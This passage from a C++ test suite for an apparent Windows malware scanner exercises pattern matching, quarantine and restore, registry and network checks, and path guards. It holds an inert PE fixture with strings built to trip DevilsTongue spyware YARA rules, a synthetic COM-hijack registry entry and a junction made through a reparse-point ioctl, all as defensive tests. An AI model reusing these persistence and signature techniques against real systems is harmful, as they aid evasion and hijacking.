        write(patternRoot + "/too-large.fixture", QByteArray(1024 * 1024 + 1, 'x'));
        write(patternRoot + "/node_modules/skipped.fixture", seven);
        // Adapted from upstream: inert PE header, zero entry point and zero code sections.
        QByteArray pe(512, '\0');
        auto little = [&](int offset, quint32 value, int count) { for (int i = 0; i < count; ++i) pe[offset + i] = static_cast<char>((value >> (8 * i)) & 0xff); };
        pe[0] = 'M'; pe[1] = 'Z'; little(0x3c, 0x80, 4); pe[0x80] = 'P'; pe[0x81] = 'E';
        little(0x84, 0x8664, 2); little(0x94, 240, 2); little(0x96, 0x2022, 2); little(0x98, 0x20b, 2);
        static constexpr char inertStrings[] = "Harmless header and strings; no code sections.\0NtQueryInformationThread\0StackWalk64\0ConvertSidToStringSidW\0SMNew.dll\0";
        pe.append(inertStrings, sizeof(inertStrings) - 1);
        write(patternRoot + "/header.fixture", pe);
        auto patterns = zeroday::collectPatterns(patternRoot, stop, progress);
        const auto matches = patterns.value("findings").toList();
        check(patterns.value("checked").toInt() == 4 && matches.size() == 2, "Both pinned rules match inert fixtures; clean and six-pattern controls do not match");
        check(patterns.value("coverage").toList().last().toMap().value("state") == "partial", "Oversized/pruned files leave explicit pattern gaps");
        bool malpediaHit = false, msticHit = false;
        for (const auto& item : matches) {
            const auto match = item.toMap();
            check(match.value("evidence") == "file-pattern" && match.value("verdict") == "needs_review", "Pattern hit is not exact sample identification");
            if (match.value("indicator") == "win_devilstongue_auto") malpediaHit = match.value("fileSha256") == hash(seven) && match.value("license") == "CC BY-SA 4.0";
            if (match.value("indicator") == "MAL_DevilsTongue_HijackDll") msticHit = match.value("fileSha256") == hash(pe) && match.value("license") == "DRL 1.1";
        }
        check(malpediaHit && msticHit, "Both pattern findings retain full digest and separate licenses");
        check(zeroday::persistInvestigationReport(dbPath, &patterns, "2026-11-07T00:00:00Z", "fixture-date").isEmpty(), "Pattern findings persist as actionable file evidence");
        std::atomic_bool patternCancelled{true};
        check(zeroday::collectPatterns(patternRoot, patternCancelled, progress).value("checked").toInt() == 0, "Pattern cancellation before reading");
        check(zeroday::collectPatterns("//server/share", stop, progress).value("coverage").toList().last().toMap().value("state") == "failed", "Pattern remote root refused");
    } else std::cout << "SKIP: optional YARA-X not installed\n";
    { Db db(dbPath); check(db.scalar("SELECT count(*) FROM network_observations WHERE session_id='" + persistedNetwork.value("id").toString() + "'").toInt() == 4, "All synthetic socket observations persisted"); }
#ifdef Q_OS_WIN
    // Controlled loopback service; no traffic leaves this machine. Native tables
    // are inspected in memory, but only this process's fixture sockets are asserted.
    QTcpServer loopbackServer;
    check(loopbackServer.listen(QHostAddress::LocalHost, 0), "Controlled loopback listener opened");
    QTcpSocket loopbackClient;
    loopbackClient.connectToHost(QHostAddress::LocalHost, loopbackServer.serverPort());
    check(loopbackClient.waitForConnected(2000) && loopbackServer.waitForNewConnection(2000), "Controlled loopback connection established");
    auto* accepted = loopbackServer.nextPendingConnection();
    QUdpSocket udp4, udp6;
    check(udp4.bind(QHostAddress::LocalHost, 0), "Controlled IPv4 UDP socket bound");
    const bool hasIpv6 = udp6.bind(QHostAddress::LocalHostIPv6, 0);
    const auto nativeNetwork = zeroday::collectNetwork(indicators, stop, progress);
    bool foundListener = false, foundConnection = false, foundUdp = false, foundUdp6 = false, foundProcess = false;
    for (const auto& item : nativeNetwork.value("observations").toList()) {
        const auto row = item.toMap();
        if (row.value("pid").toLongLong() != QCoreApplication::applicationPid()) continue;
        const auto port = row.value("localPort").toUInt();
        if (row.value("protocol") == "TCP" && port == loopbackServer.serverPort()) {
            foundListener |= row.value("kind") == "listener";
            foundConnection |= row.value("state") == "established";
            foundProcess |= !row.value("process").toString().isEmpty() && !row.value("processStarted").toString().isEmpty();
        }
        if (row.value("protocol") == "UDP") {
            foundUdp |= row.value("family").toInt() == 4 && port == udp4.localPort();
            foundUdp6 |= hasIpv6 && row.value("family").toInt() == 6 && port == udp6.localPort();
        }
    }
    check(foundListener && foundConnection && foundProcess, "Native TCP table resolves controlled listener, established state and process lifetime");
    check(foundUdp, "Native UDP IPv4 fixture discovered");
    if (hasIpv6) check(foundUdp6, "Native UDP IPv6 fixture discovered");
    else std::cout << "SKIP: loopback IPv6 unavailable\n";
    loopbackClient.abort(); if (accepted) { accepted->abort(); delete accepted; }
    loopbackServer.close(); udp4.close(); udp6.close();
    const auto registryRoot = QString("Software\\ZeroDayScannerFixture\\") + uuid();
    const auto sub = registryRoot + "\\{fixture}\\InprocServer32"; HKEY key = nullptr;
    check(RegCreateKeyExW(HKEY_CURRENT_USER, reinterpret_cast<LPCWSTR>(sub.utf16()), 0, nullptr, 0, KEY_WRITE | KEY_WOW64_64KEY, nullptr, &key, nullptr) == ERROR_SUCCESS, "Synthetic registry subtree");
    if (key) {
        const QString value = "C:\\fixture.invalid\\test.dll";
        check(RegSetValueExW(key, nullptr, 0, REG_SZ, reinterpret_cast<const BYTE*>(value.utf16()), static_cast<DWORD>((value.size() + 1) * 2)) == ERROR_SUCCESS, "Synthetic COM value");
        RegCloseKey(key);
        const auto registry = zeroday::collectRegistry(indicators, stop, progress, registryRoot);
        const auto hits = registry.value("findings").toList();
        check(!hits.isEmpty(), "Fixture-only COM match");
        if (!hits.isEmpty()) check(hits.first().toMap().value("evidence") == "persistence", "Registry grade");
        check(RegDeleteTreeW(HKEY_CURRENT_USER, reinterpret_cast<LPCWSTR>(registryRoot.utf16())) == ERROR_SUCCESS, "Fixture registry subtree removed");
    }
#endif
    stop = true;
    browser = zeroday::collectBrowsers(indicators, stop, progress, {QVariantMap{{"path", profile}, {"name", "Fixture"}}});
    check(browser.value("checked").toInt() == 0, "Cancelled browser reads nothing");
#ifdef Q_OS_WIN
    // Real file response is exercised only inside this disposable fixture root.
    stop = false;
    auto actionFixture = [&](const QString& name, const QByteArray& bytes) {
        const auto file = root + "/response/" + name; write(file, bytes);
        const auto finding = uuid(), observation = uuid(), sha = hash(bytes);
        Db db(dbPath); QSqlQuery query(db.db);
        auto execute = [&](const QString& sql, const QVariantList& args) {
            check(query.prepare(sql), query.lastError().text()); for (const auto& arg : args) query.addBindValue(arg);
            check(query.exec(), query.lastError().text()); query.finish();
        };
        execute("INSERT OR IGNORE INTO file_contents(sha256,size_bytes,first_seen_utc,last_seen_utc) VALUES(?,?,?,?)", {sha, bytes.size(), "2026-11-07", "2026-11-07"});
        execute("INSERT INTO file_observations(id,scan_id,platform_identity,observed_path,extension,sha256,hash_state,outcome,observed_utc) VALUES(?,?,?,?,?,?,'complete','completed',?)",
            {observation, scanId, zeroday::fileIdentity(file), file, ".fixture", sha, "2026-11-07"});
        execute("INSERT INTO findings(id,scan_id,file_observation_id,artifact_kind,evidence_digest,evidence_grade,verdict,indicator,indicator_tier,source,rule_id,rule_version,observed_utc,explanation) VALUES(?,?,?,'local_file',?,'on-disk','needs_review',?,'test','fixture','fixture','1','2026-11-07','Synthetic response test')",
            {finding, scanId, observation, hash(finding.toUtf8()), sha});
        return QVariantMap{{"id", finding}, {"path", file}, {"hash", sha}};
    };
    auto act = [&](const QVariantMap& fixture, const QString& action, const QString& destination = QString{},
                   zeroday::ResponseFault fault = zeroday::ResponseFault::none) {
        return zeroday::performResponse(dbPath, action, fixture.value("id").toString(), fixture.value("path").toString(),
            fixture.value("hash").toString(), destination, stop, fault);
    };
    const auto normal = actionFixture("normal.fixture", "PRIVATE_SYNTHETIC_QUARANTINE_BYTES");
    auto result = act(normal, "quarantine");
    check(result.value("ok").toBool(), "Quarantine: " + result.value("message").toString());
    check(!QFileInfo::exists(normal.value("path").toString()), "Verified quarantine removes original");
    const auto restored = root + "/response/restored.fixture";
    result = act(normal, "restore", restored);
    check(result.value("ok").toBool(), "Restore: " + result.value("message").toString());
    QFile restoredFile(restored);
    check(restoredFile.open(QIODevice::ReadOnly) && restoredFile.readAll() == "PRIVATE_SYNTHETIC_QUARANTINE_BYTES", "Restore exact bytes"); restoredFile.close();
    QString normalEntry, normalObject;
    { Db db(dbPath); QSqlQuery q(db.db); q.prepare("SELECT q.id,q.vault_object_id FROM quarantine_entries q JOIN action_journal a ON a.id=q.action_id WHERE a.finding_id=?"); q.addBindValue(normal.value("id")); check(q.exec() && q.next(), "Vault entry selected by exact id"); normalEntry = q.value(0).toString(); normalObject = root + "/database/quarantine/" + q.value(1).toString() + ".zqv"; }
    check(!zeroday::deleteVaultCopy(dbPath, normalEntry, normal.value("path").toString(), QString(64,'b'), stop).value("ok").toBool() && QFileInfo::exists(normalObject), "Vault deletion rejects mismatched confirmation and preserves copy");
    stop = true;
    check(!zeroday::deleteVaultCopy(dbPath, normalEntry, normal.value("path").toString(), normal.value("hash").toString(), stop).value("ok").toBool() && QFileInfo::exists(normalObject), "Cancelled vault deletion preserves copy");
    stop = false;
    result = zeroday::deleteVaultCopy(dbPath, normalEntry, normal.value("path").toString(), normal.value("hash").toString(), stop);
    check(result.value("ok").toBool() && !QFileInfo::exists(normalObject) && QFileInfo::exists(restored), "Confirmed vault deletion preserves restored file: " + result.value("message").toString());
    check(!zeroday::deleteVaultCopy(dbPath, normalEntry, normal.value("path").toString(), normal.value("hash").toString(), stop).value("ok").toBool(), "Repeated vault deletion is refused");
    { Db db(dbPath); check(db.scalar("SELECT state FROM quarantine_entries WHERE id='" + normalEntry + "'") == "deleted", "Vault deletion state persisted"); }
    for (const auto fault : {zeroday::ResponseFault::after_prepare, zeroday::ResponseFault::after_source_removed}) {
        const auto fixture = actionFixture("vault-interrupt-" + QString::number(int(fault)) + ".fixture", "vault deletion fault bytes");
        check(act(fixture, "quarantine").value("ok").toBool(), "Quarantine for vault deletion interruption");
        QString entry, object;
        { Db db(dbPath); QSqlQuery q(db.db); q.prepare("SELECT q.id,q.vault_object_id FROM quarantine_entries q JOIN action_journal a ON a.id=q.action_id WHERE a.finding_id=?"); q.addBindValue(fixture.value("id")); check(q.exec() && q.next(), "Fault vault entry selected"); entry=q.value(0).toString(); object=root+"/database/quarantine/"+q.value(1).toString()+".zqv"; }
        check(!zeroday::deleteVaultCopy(dbPath,entry,fixture.value("path").toString(),fixture.value("hash").toString(),stop,fault).value("ok").toBool(), "Vault interruption reported");
        zeroday::recoverResponses(dbPath);
        { Db db(dbPath); check(db.scalar("SELECT state FROM quarantine_entries WHERE id='"+entry+"'")=="recovery_required", "Interrupted vault deletion has truthful recovery state"); }
        check(QFileInfo::exists(object)==(fault==zeroday::ResponseFault::after_prepare), "Recovery does not remove a surviving vault copy");
    }
    const auto changed = actionFixture("changed.fixture", "original");
    write(changed.value("path").toString(), "changed");
    check(!act(changed, "permanent_delete").value("ok").toBool() && QFileInfo::exists(changed.value("path").toString()), "Changed content refused");
    const auto linked = actionFixture("linked.fixture", "linked fixture");
    check(CreateHardLinkW(native(root + "/response/alias.fixture").c_str(), native(linked.value("path").toString()).c_str(), nullptr), "Response hard-link fixture");
    check(!act(linked, "quarantine").value("ok").toBool() && QFileInfo::exists(linked.value("path").toString()), "Hard-link ambiguity refused");
    const auto gone = actionFixture("delete.fixture", "delete fixture");
    result = act(gone, "permanent_delete");
    check(result.value("ok").toBool() && !QFileInfo::exists(gone.value("path").toString()), "Explicit permanent delete fixture");
    int faultNumber = 0;
    for (const auto fault : {zeroday::ResponseFault::after_prepare, zeroday::ResponseFault::copy_write, zeroday::ResponseFault::copy_corrupt,
                            zeroday::ResponseFault::after_copy, zeroday::ResponseFault::database_commit, zeroday::ResponseFault::after_source_removed}) {
        const auto fixture = actionFixture(QString("failure-%1.fixture").arg(++faultNumber), "fault fixture bytes");
        result = act(fixture, "quarantine", {}, fault);
        check(!result.value("ok").toBool(), "Injected failure reported");
        const bool sourceRemoved = fault == zeroday::ResponseFault::after_source_removed;
        check(QFileInfo::exists(fixture.value("path").toString()) != sourceRemoved, "Original preserved until verified-copy boundary");
        zeroday::recoverResponses(dbPath);
        if (fault == zeroday::ResponseFault::after_copy || fault == zeroday::ResponseFault::database_commit || sourceRemoved) {
            const auto target = root + QString("/response/recovered-%1.fixture").arg(faultNumber);
            result = act(fixture, "restore", target);
            check(result.value("ok").toBool(), "Restart recovery restore: " + result.value("message").toString());
            QFile recovered(target); check(recovered.open(QIODevice::ReadOnly) && recovered.readAll() == "fault fixture bytes", "Recovery exact bytes");
        }
    }
    const auto restoreFailures = actionFixture("restore-failure.fixture", "restore failure bytes");
    check(act(restoreFailures, "quarantine").value("ok").toBool(), "Quarantine for restore failure tests");
    const auto collision = root + "/response/collision.fixture"; write(collision, "DO NOT OVERWRITE");
    check(!act(restoreFailures, "restore", collision).value("ok").toBool(), "Restore collision refused");
    QFile collisionFile(collision); check(collisionFile.open(QIODevice::ReadOnly) && collisionFile.readAll() == "DO NOT OVERWRITE", "Collision content preserved"); collisionFile.close();
    const auto partialRestore = root + "/response/partial.fixture";
    check(!act(restoreFailures, "restore", partialRestore, zeroday::ResponseFault::restore_write).value("ok").toBool() && !QFileInfo::exists(partialRestore), "Partial restore cleaned up; vault retained");
    check(act(restoreFailures, "restore", root + "/response/retry.fixture").value("ok").toBool(), "Restore remains possible after write failure");
    const auto rename = actionFixture("rename.fixture", "rename fixture");
    check(act(rename, "quarantine", {}, zeroday::ResponseFault::rename_attempt).value("ok").toBool(), "Ancestor and source rename attempts blocked while handles held");
    const auto ads = actionFixture("streams.fixture", "main stream");
    write(ads.value("path").toString() + ":extra", "alternate stream");
    check(!act(ads, "quarantine").value("ok").toBool() && QFileInfo::exists(ads.value("path").toString()), "Alternate stream content never silently discarded");
    const auto wrongConfirmation = zeroday::performResponse(dbPath, "permanent_delete", ads.value("id").toString(),
        ads.value("path").toString(), QString(64, '0'), {}, stop);
    check(!wrongConfirmation.value("ok").toBool(), "Exact hash confirmation enforced");
    check(!act(restoreFailures, "restore", QCoreApplication::applicationDirPath() + "/forbidden.fixture").value("ok").toBool(), "Protected application destination refused");
    const auto symlink = root + "/response/symlink.fixture";
    const bool symlinkCreated = CreateSymbolicLinkW(native(symlink).c_str(), native(ads.value("path").toString()).c_str(), 0x2) != FALSE;
    if (symlinkCreated) check(!zeroday::localPathProblem(symlink).isEmpty(), "Real symlink refused by local path guard");
    else std::cout << "SKIP: Windows symbolic-link creation privilege unavailable. NTFS junctions are tested separately.\n";
    const auto junctionVictim = actionFixture("real/junction.fixture", "junction target");
    const auto junctionPath = root + "/response/junction";
    QDir().mkpath(junctionPath);
    HANDLE junctionHandle = CreateFileW(native(junctionPath).c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING,
        FILE_FLAG_OPEN_REPARSE_POINT | FILE_FLAG_BACKUP_SEMANTICS, nullptr);
    bool junctionCreated = false;
    if (junctionHandle != INVALID_HANDLE_VALUE) {
        const auto print = QDir::toNativeSeparators(root + "/response/real");
        const auto substitute = QString("\\??\\") + print;
        const auto subBytes = substitute.size() * 2, printBytes = print.size() * 2;
        QByteArray buffer(16 + subBytes + 2 + printBytes + 2, '\0');
        const DWORD tag = IO_REPARSE_TAG_MOUNT_POINT;
        const WORD dataSize = static_cast<WORD>(buffer.size() - 8), subOffset = 0,
            subLength = static_cast<WORD>(subBytes), printOffset = static_cast<WORD>(subBytes + 2),
            printLength = static_cast<WORD>(printBytes);
        std::memcpy(buffer.data(), &tag, 4); std::memcpy(buffer.data() + 4, &dataSize, 2);
        std::memcpy(buffer.data() + 8, &subOffset, 2); std::memcpy(buffer.data() + 10, &subLength, 2);
        std::memcpy(buffer.data() + 12, &printOffset, 2); std::memcpy(buffer.data() + 14, &printLength, 2);
        std::memcpy(buffer.data() + 16, substitute.utf16(), subBytes);
        std::memcpy(buffer.data() + 16 + printOffset, print.utf16(), printBytes);
        DWORD returned = 0;
        junctionCreated = DeviceIoControl(junctionHandle, FSCTL_SET_REPARSE_POINT, buffer.data(), buffer.size(), nullptr, 0, &returned, nullptr) != FALSE;
        CloseHandle(junctionHandle);
    }
    check(junctionCreated, "Real NTFS junction fixture created");
    if (junctionCreated) {
        const auto aliasPath = junctionPath + "/junction.fixture";
        check(!zeroday::localPathProblem(aliasPath).isEmpty(), "Junction traversal refused");
        { Db db(dbPath); QSqlQuery q(db.db); q.prepare("UPDATE file_observations SET observed_path=? WHERE id=(SELECT file_observation_id FROM findings WHERE id=?)");
          q.addBindValue(aliasPath); q.addBindValue(junctionVictim.value("id")); check(q.exec(), q.lastError().text()); }
        auto aliasFinding = junctionVictim; aliasFinding["path"] = aliasPath;
        check(!act(aliasFinding, "quarantine").value("ok").toBool() && QFileInfo::exists(junctionVictim.value("path").toString()), "Response rejects junction and preserves target");
        check(RemoveDirectoryW(native(junctionPath).c_str()), "Remove junction itself without traversing target");
    }
    const auto vaultFiles = QDir(root + "/database/quarantine").entryInfoList({"*.zqv"}, QDir::Files);
    check(!vaultFiles.isEmpty(), "Opaque vault objects exist");
    for (const auto& file : vaultFiles) {
        QFile encrypted(file.absoluteFilePath()); check(encrypted.open(QIODevice::ReadOnly), "Vault readable by owner");
        const auto bytes = encrypted.readAll(); check(!bytes.contains("PRIVATE_SYNTHETIC_QUARANTINE_BYTES"), "Quarantine content encrypted");
        HANDLE execute = CreateFileW(native(file.absoluteFilePath()).c_str(), FILE_EXECUTE, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
        check(execute == INVALID_HANDLE_VALUE, "Vault objects deny execute permission");
        if (execute != INVALID_HANDLE_VALUE) CloseHandle(execute);
    }
#endif
    auto waitHistory = [&] {
        QElapsedTimer elapsed; elapsed.start();
        while (history.busy() && elapsed.elapsed() < 10000) { QCoreApplication::processEvents(); QThread::msleep(1); }
        check(!history.busy(), "History maintenance completes");
    };
    history.forgetScan("old"); waitHistory();
    { Db db(dbPath); check(db.scalar("SELECT count(*) FROM scans WHERE id='old'").toInt() == 0, "Explicit scan metadata purge"); }
#ifdef Q_OS_WIN
    history.forgetScan(scanId); waitHistory();
    { Db db(dbPath); check(db.scalar("SELECT count(*) FROM scans WHERE id='" + scanId + "'").toInt() == 1, "Response recovery metadata cannot be purged"); }
#endif
    {
        zeroday::FileScanWorker pausedWorker(dbPath, uuid(), files, root + "/fixture.tsv");
        std::atomic_bool released{false};
        pausedWorker.requestPause(true);
        std::thread waiting([&] { pausedWorker.waitWhilePaused(); released = true; });
        QThread::msleep(20); check(!released, "Pause gate blocks before reading");
        pausedWorker.requestPause(false); waiting.join(); check(released, "Resume releases pause gate");
        released = false; pausedWorker.requestPause(true);
        std::thread cancelledWait([&] { pausedWorker.waitWhilePaused(); released = true; });
        pausedWorker.requestCancel(); cancelledWait.join(); check(released, "Cancellation releases paused worker without deadlock");
        zeroday::ScanController view(false, {});
        view.setRootFromUrl(QUrl::fromLocalFile("C:/Synthetic")); view.setRootFromUrl({});
        check(view.selectedRoot().isEmpty(), "Clearing target does not select current directory");
        auto* observations = qobject_cast<zeroday::FileObservationModel*>(view.fileObservationModel());
        observations->appendObservation({{"path","z.exe"},{"extension",".exe"},{"sha256",QString(64,'a')},{"outcome","completed"}});
        observations->appendObservation({{"path","a.txt"},{"extension",".txt"},{"outcome","failed"}});
        auto* ui = qobject_cast<zeroday::UiState*>(view.ui());
        auto* proxy = qobject_cast<zeroday::ReviewProxy*>(ui->files());
        proxy->orderBy("path"); check(proxy->get(0).value("path") == "a.txt", "File table sorts by path");
        proxy->orderBy("path",true); check(proxy->get(0).value("path") == "z.exe", "File table reverses sorting");
        proxy->setQuery(".TXT"); check(proxy->rowCount()==1 && proxy->get(0).value("path")=="a.txt", "File filter is case insensitive");
        proxy->setQuery(QString(64,'a')); check(proxy->rowCount()==1,"Full hash filter");
        proxy->setQuery("no match"); check(proxy->rowCount()==0,"Empty filtered result");
        check(zeroday::ReviewRows::normalize({{"verdict","known_malicious"}}).value("severity")=="High", "Published content match priority");
        check(zeroday::ReviewRows::normalize({{"verdict","needs_review"}}).value("severity")=="Medium", "Heuristic remains review priority");
        ui->setReducedMotion(true); ui->setStartPaused(true); ui->setCompactDensity(true);
        check(ui->compactDensity(), "Compact density can be switched on");
        ui->resetPreferences();
        check(!ui->reducedMotion() && !ui->startPaused() && !ui->compactDensity(), "Reset presentation preferences");
        check(zeroday::ReviewRows::normalize({{"verdict","unclassified"},{"tier","heuristic-info"}}).value("severity")=="Info",
              "Signed system-file note is informational");
        check(zeroday::ReviewRows::normalize({{"verdict","needs_review"},{"trusted",true}}).value("severity")=="Trusted",
              "Trusted content has its own priority");
        check(zeroday::ReviewRows::normalize({{"verdict","known_malicious"},{"trusted",true},{"trustConflict",true}}).value("severity")=="High",
              "Trust never outranks a published match");
    }
    {
        // Job runner (Scan center): nothing at launch, validated targets, persisted results, synthetic folder only.
        const auto jobFiles = root + "/job-files";
        write(jobFiles + "/note.txt", "job runner fixture");
        zeroday::ScanController controller(true, dbPath);
        auto* runner = qobject_cast<zeroday::JobRunner*>(controller.jobs());
        check(runner && !runner->active() && runner->queued() == 0 && !controller.running(), "Constructing the app queues and runs nothing");
        check(runner->profiles().size() >= 4, "Built-in scan profiles listed");
        check(!runner->startChecks({"filesystem"}, root + "/does-not-exist", "Bad target").value("ok").toBool(), "Missing target refused");
        check(!runner->startChecks({"format-disk"}, jobFiles, "Unknown").value("ok").toBool(), "Unknown check refused");
        check(!runner->startChecks({}, jobFiles, "Empty").value("ok").toBool(), "Empty check list refused");
        const auto saved = runner->saveProfile("Synthetic folder", {"filesystem"}, jobFiles);
        check(saved.value("ok").toBool() && runner->profiles().size() >= 5, "Custom profile saved");
        QString savedId;
        for (const auto& value : runner->profiles()) if (value.toMap().value("name") == "Synthetic folder") savedId = value.toMap().value("id").toString();
        QEventLoop wait; bool batchDone = false;
        QObject::connect(runner, &zeroday::JobRunner::batchFinished, &wait, [&] { batchDone = true; wait.quit(); });
        QTimer::singleShot(60000, &wait, &QEventLoop::quit);
        const auto started = runner->startProfile(savedId, {});
        check(started.value("ok").toBool() && started.value("queued").toInt() == 1, "Saved profile queues one filesystem job");
        wait.exec();
        check(batchDone && !runner->active(), "Queued job ran to completion");
        const auto last = runner->jobs().isEmpty() ? QVariantMap{} : runner->jobs().first().toMap();
        check(last.value("kind") == "filesystem" && last.value("state") == "completed", "Job state recorded as completed: " + last.value("message").toString());
        { Db db(dbPath); check(db.scalar("SELECT count(*) FROM jobs WHERE state='completed' AND kind='filesystem'").toInt() >= 1, "Job persisted"); }
        check(runner->deleteProfile(savedId) && runner->profiles().size() == 4, "Custom profile deleted");
        { Db db(dbPath); db.exec("INSERT INTO jobs(id,batch_id,profile_name,kind,state,created_utc) VALUES('stale','b','Quick scan','registry','running','2026-01-01')"); }
        check(zeroday::initialize_database(dbPath).ready, "Reopen database");
        { Db db(dbPath); check(db.scalar("SELECT state FROM jobs WHERE id='stale'") == "interrupted", "Unfinished job marked interrupted on restart"); }
    }
    {
        // Notification center (M11): history, unread state, pop-up policy, persistence.
        zeroday::NotificationCenter center(true, dbPath);
        center.clear();
        int popups = 0; QString lastBody;
        QObject::connect(&center, &zeroday::NotificationCenter::popupRequested,
                         [&](const QString&, const QString& body, const QString&, const QString&) { ++popups; lastBody = body; });
        center.setMinimumSeverity("info");
        center.setQuietHours(false, 22, 7);
        for (const auto* kind : {"scan_finished", "findings", "known_malicious", "check_failed", "action_finished"}) center.setPopupEnabled(kind, true);
        center.resetPopupTimer();
        center.post(zeroday::NoticeKind::findings, zeroday::NoticeSeverity::warning, "Items need review", "3 item(s) need review.", "FindingsPage");
        check(center.items().size() == 1 && center.unread() == 1 && popups == 1 && lastBody == "3 item(s) need review.", "Notice stored and popped up");
        center.post(zeroday::NoticeKind::scan_finished, zeroday::NoticeSeverity::info, "Scan finished", "Quick scan finished.");
        check(center.items().size() == 2 && popups == 1, "Second pop-up within 10 s is folded into the bell");
        center.resetPopupTimer();
        center.setPopupEnabled("scan_finished", false);
        center.post(zeroday::NoticeKind::scan_finished, zeroday::NoticeSeverity::info, "Scan finished", "Again.");
        check(popups == 1 && center.items().size() == 3, "Disabled kind is kept but not popped up");
        center.post(zeroday::NoticeKind::findings, zeroday::NoticeSeverity::warning, QString(300, 't'), QString(900, 'b'));
        const auto newest = center.items().first().toMap();
        check(newest.value("title").toString().size() == 120 && newest.value("body").toString().size() == 500, "Notice text is bounded");
        center.markRead(center.items().first().toMap().value("id").toString());
        check(center.unread() == 3, "Mark one read");
        center.markAllRead();
        check(center.unread() == 0, "Mark all read");
        {
            zeroday::NotificationCenter reopened(true, dbPath);
            check(reopened.items().size() == 4 && reopened.unread() == 0, "Notifications persist with read state");
            check(!reopened.preferences().value("popups").toMap().value("scan_finished").toBool(), "Pop-up preference persists");
        }
        center.setPopupEnabled("scan_finished", true);
        center.clear();
        check(center.items().isEmpty(), "Clear removes history");
        check(!center.closeToTray(), "Close-to-tray is off without a tray");
        center.setTrayAvailable(true);
        center.setCloseToTray(true);
        check(center.closeToTray(), "Close-to-tray can be turned on when a tray exists");
        center.setCloseToTray(false);
    }
    {
        // Findings list (M10): new rows arrive in batches without resetting the whole list.
        zeroday::FindingModel live;
        zeroday::InvestigationController reports(false, {});
        zeroday::ReviewRows rows(&live, &reports);
        int resets = 0, inserted = 0;
        QObject::connect(&rows, &QAbstractItemModel::modelReset, [&] { ++resets; });
        QObject::connect(&rows, &QAbstractItemModel::rowsInserted, [&](const QModelIndex&, int first, int last) { inserted += last - first + 1; });
        for (int n = 0; n < 3; ++n)
            live.appendFinding({{"id", QString("live-%1").arg(n)}, {"path", "C:/fixture"}, {"verdict", "needs_review"}, {"ignored", false}});
        check(rows.rowCount() == 0 && rows.pendingRows() == 3, "New findings wait for the next batch");
        rows.flushPending();
        check(rows.rowCount() == 3 && inserted == 3 && resets == 0, "Batch inserts rows without a reset");
        live.appendFinding({{"id", "live-0"}, {"path", "C:/fixture"}, {"verdict", "needs_review"}});
        rows.flushPending();
        check(rows.rowCount() == 3, "Duplicate finding id is not shown twice");
        check(live.markIgnored("live-1", true), "Live disposition change");
        check(rows.data(rows.index(1), zeroday::ReviewRows::EntryRole).toMap().value("ignored").toBool() && resets == 0,
              "Disposition change updates one row in place");
    }
    {
        // Parallel hashing and hash reuse (M10) on a synthetic folder.
        const auto perfFiles = root + "/perf-files";
        constexpr int kFiles = 2000;
        for (int n = 0; n < kFiles; ++n) write(perfFiles + QString("/d%1/f%2.bin").arg(n % 20).arg(n), QByteArray::number(n).repeated(64));
        auto timedScan = [&](bool reuse, unsigned workers, QString* reuseNote) {
            const auto id = uuid();
            zeroday::FileScanWorker scan(dbPath, id, perfFiles, root + "/fixture.tsv");
            scan.setReuseHashes(reuse);
            scan.setMaxHashWorkers(workers);
            QVariantMap totals;
            QObject::connect(&scan, &zeroday::FileScanWorker::totalsChanged, [&](const QVariantMap& map, const QVariantList&) { totals = map; });
            QElapsedTimer clock; clock.start();
            scan.run();
            const auto elapsed = clock.elapsed();
            Db db(dbPath);
            *reuseNote = db.scalar("SELECT COALESCE((SELECT reason FROM coverage WHERE scan_id='" + id + "' AND check_id='hash-reuse'),'')").toString();
            check(totals.value("hashed").toInt() == kFiles && totals.value("discovered").toInt() == kFiles, "Every synthetic file hashed exactly once");
            return elapsed;
        };
        QString note;
        const auto single = timedScan(false, 1, &note);
        check(note.isEmpty(), "No reuse when reuse is off");
        const auto parallel = timedScan(false, 0, &note);
        const auto reusedTime = timedScan(true, 0, &note);
        check(note.isEmpty(), "First reuse-enabled scan fills the cache only");
        const auto reusedAgain = timedScan(true, 0, &note);
        check(note.contains(QString::number(kFiles)), "Unchanged files reuse their hash: " + note);
        write(perfFiles + "/d0/f0.bin", "changed content and size");
        timedScan(true, 0, &note);
        check(note.contains(QString::number(kFiles - 1)), "Changed file is hashed again: " + note);
        std::cout << "BENCH " << kFiles << " small files: 1 reader " << single << " ms; automatic readers " << parallel
                  << " ms; reuse fill " << reusedTime << " ms; reuse hit " << reusedAgain << " ms\n";
        // Large files: hashing dominates, so parallel readers should help on solid-state storage.
        const auto bigFiles = root + "/perf-big";
        constexpr int kBig = 24;
        const QByteArray block(8 * 1024 * 1024, 'z');
        for (int n = 0; n < kBig; ++n) write(bigFiles + QString("/big%1.bin").arg(n), block + QByteArray::number(n));
        auto bigScan = [&](unsigned workers) {
            zeroday::FileScanWorker scan(dbPath, uuid(), bigFiles, root + "/fixture.tsv");
            scan.setReuseHashes(false);
            scan.setMaxHashWorkers(workers);
            QElapsedTimer clock; clock.start();
            scan.run();
            return clock.elapsed();
        };
        const auto bigSingle = bigScan(1);
        const auto bigParallel = bigScan(0);
        std::cout << "BENCH " << kBig << " x 8 MiB files: 1 reader " << bigSingle << " ms; automatic readers "
                  << bigParallel << " ms\n";
        QDir(bigFiles).removeRecursively();
    }
    {
        // Storage usage (M13): metadata-only walk of a synthetic tree with known sizes.
        const auto tree = root + "/storage-tree";
        write(tree + "/Videos/clip.mp4", QByteArray(3 * 1024 * 1024, 'v'));
        write(tree + "/Videos/sub/trailer.mkv", QByteArray(1024 * 1024, 'w'));
        write(tree + "/Downloads/setup.exe", QByteArray(200 * 1024, 'e'));
        write(tree + "/Docs/a.txt", QByteArray(10, 't'));
        write(tree + "/Docs/b.txt", QByteArray(20, 't'));
        write(tree + "/Docs/notes.md", QByteArray(5000, 'n'));
        write(tree + "/Locked/hidden.bin", QByteArray(4096, 'h'));
        std::uint64_t expectedFiles = 7, expectedBytes = 3 * 1024 * 1024 + 1024 * 1024 + 200 * 1024 + 10 + 20 + 5000 + 4096;
#ifdef Q_OS_WIN
        const auto nativeTree = [&](const QString& relative) { return QDir::toNativeSeparators(tree + relative).toStdWString(); };
        check(CreateHardLinkW(nativeTree("/Videos/clip-link.mp4").c_str(), nativeTree("/Videos/clip.mp4").c_str(), nullptr),
              "Storage hard-link fixture");
        // Sparse file: 64 MiB logical, almost nothing allocated.
        {
